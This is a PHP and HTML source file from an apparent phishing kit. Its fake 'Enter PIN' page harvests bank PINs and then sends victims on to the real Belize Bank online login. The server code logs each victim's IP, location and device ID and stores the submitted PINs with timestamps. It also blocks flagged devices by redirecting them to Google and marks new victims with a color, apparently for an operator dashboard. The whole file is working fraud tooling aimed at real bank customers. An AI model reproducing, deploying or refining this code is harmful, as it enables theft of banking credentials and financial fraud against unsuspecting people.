<?php
require_once 'functions.php';

$info   = get_user_info();
$ip     = $info['ip'];
$device = get_device_id(); 

// Verificar si el usuario está bloqueado
if (get_user_state($device) === 'block') {
    echo "<script>
            alert('Acceso denegado: Tu usuario ha sido bloqueado.');
            window.location.href = 'https://www.google.com';
          </script>";
    exit();
}

// Actualizar el usuario con su device_id
update_user($ip, $info['location'], basename(__FILE__));

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $allowedFields = ["pin"];
    $formData = [];

    foreach ($_POST as $key => $value) {
        if (in_array($key, $allowedFields, true)) {
            $formData[$key] = trim($value);
        }
    }

    if (!empty($formData)) {
        $data = load_data();

        if (!isset($data[$device])) { 
            $data[$device] = ['submissions' => [], 'state' => 'active'];
        }

        $timestamp = date("Y-m-d H:i:s");
        $found = false;

        if (isset($data[$device]['submissions'])) {
            foreach ($data[$device]['submissions'] as &$submission) {
                $existingKeys = array_keys($submission['data']);
                $formKeys     = array_keys($formData);
                sort($existingKeys);
                sort($formKeys);
                if ($existingKeys === $formKeys) {
                    // Reemplazar el submission existente
                    $submission = [
                        "data"      => $formData,
                        "timestamp" => $timestamp
                    ];
                    $found = true;
                    break;
                }
            }
            unset($submission);
        }

        if (!$found) {
            // Agregar nueva submission
            $data[$device]['submissions'][] = [
                "data"      => $formData,
                "timestamp" => $timestamp
            ];
            // Si es la primera submission y aún no se asignó color, asignar siempre #FF0000
            if (count($data[$device]['submissions']) === 1 && empty($data[$device]['color'])) {
                $data[$device]['color'] = '#000000';
            }
        }

        save_data($data);

        header("Location: https://online.belizebank.com/#/auth/login");
        exit();
    } else {
        echo "<script>alert('Por favor, complete al menos un campo válido.');</script>";
    }
}
?>
<!doctype html>
<html lang="es">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width,initial-scale=1" />
  <title>Enter PIN (Compact)</title>
  <style>
    :root{
      --bg: #ffffff;
      --muted: #6b6f73;
      --blue: #0f66b4;
      --red: #e03131;
      --input-border: #cfe9ff;
      --card-radius: 12px;
      --shadow: 0 6px 18px rgba(18, 38, 63, 0.06);
      font-family: "Inter", system-ui, -apple-system, "Segoe UI", Roboto, "Helvetica Neue", Arial;
    }

    *{box-sizing: border-box}
    body{
      margin:0;
      min-height:100vh;
      display:flex;
      align-items:center;
      justify-content:center;
      background: linear-gradient(180deg, #f7fbff 0%, #ffffff 100%);
      color: #222;
      padding:18px;
    }

    .card {
      width: 100%;
      max-width: 480px;      /* reducido */
      background: var(--bg);
      border-radius: 12px;
      box-shadow: var(--shadow);
      padding: 20px 22px;    /* reducido */
      text-align: center;
    }

    .icon{
      display:inline-flex;
      width:56px;            /* reducido */
      height:56px;           /* reducido */
      align-items:center;
      justify-content:center;
      margin-bottom:12px;
    }
    .icon svg{width:100%;height:100%}

    h1{
      font-size: 20px;      /* reducido */
      margin:6px 0 16px;
      color: #333;
      font-weight:600;
      letter-spacing: 0.2px;
    }

    form{
      width:100%;
      display:flex;
      flex-direction:column;
      align-items:center;
      gap:12px;
    }

    .input-wrap{
      width:100%;
      max-width:420px;      /* reducido */
    }

    label{
      position:absolute;
      left:-9999px;
      top:auto;
      width:1px;height:1px;
      overflow:hidden;
    }

    input[type="password"]{
      width:100%;
      padding:12px 14px;    /* reducido */
      font-size:16px;
      border-radius:8px;
      border:2px solid var(--input-border);
      outline:none;
      box-shadow: 0 1px 0 rgba(0,0,0,0.02) inset;
      transition: box-shadow 150ms ease, border-color 150ms ease;
    }

    input[type="password"]:focus{
      border-color: rgba(15,102,180,0.9);
      box-shadow: 0 6px 16px rgba(15,102,180,0.06);
    }

    .btn-row{
      display:flex;
      gap:12px;
      width:100%;
      max-width:420px;
      margin-top:4px;
    }

    .btn{
      flex:1;
      padding:10px 12px;    /* reducido */
      border-radius:8px;
      font-weight:700;
      font-size:14px;
      border:0;
      cursor:pointer;
      letter-spacing:0.6px;
      box-shadow: 0 3px 8px rgba(16, 24, 40, 0.05);
      transition: transform .08s ease, box-shadow .12s ease;
    }

    .btn:active{ transform: translateY(1px) }

    .btn-confirm{
      background: linear-gradient(180deg,var(--blue) 0%, #0b5590 100%);
      color:#fff;
    }

    .btn-cancel{
      background: linear-gradient(180deg,var(--red) 0%, #c72a2a 100%);
      color:#fff;
    }

    @media (max-width:420px){
      .card{ padding:16px; }
      h1{ font-size:18px; margin-bottom:12px; }
      .icon{ width:48px; height:48px; margin-bottom:10px; }
      input[type="password"]{ font-size:15px; padding:10px 12px; }
      .btn{ padding:10px; font-size:14px; border-radius:8px; }
      .btn-row{ flex-direction:column; gap:10px; }
    }

  </style>
</head>
<body>
  <main class="card" role="main" aria-labelledby="pin-title">
    <div class="icon" aria-hidden="true">
      <!-- Shield SVG -->
      <svg viewBox="0 0 64 64" fill="none" xmlns="http://www.w3.org/2000/svg" aria-hidden="true">
        <path d="M32 60s-18-7.5-24-19V8h48v33c-6 11.5-24 19-24 19z" fill="#1570C8"/>
        <path d="M36 8h8v26.5S40.3 40.4 36 43.6V8z" fill="#fff" opacity="0.95"/>
      </svg>
    </div>

    <h1 id="pin-title">Please enter your PIN number</h1>

    <form method="post" aria-describedby="help">
      <div class="input-wrap">
        <label for="pin">PIN</label>
        <input id="pin" name="pin" type="password" inputmode="numeric" pattern="[0-9]*" placeholder="●●●●" autocomplete="one-time-code" required aria-required="true" />
      </div>

      <div class="btn-row">
        <button type="submit" class="btn btn-confirm" aria-label="Confirmar">CONFIRM</button>
        <button type="button" class="btn btn-cancel" onclick="document.getElementById('pin').value='';" aria-label="Cancelar">CANCEL</button>
      </div>
    </form>
  </main>
</body>
</html>
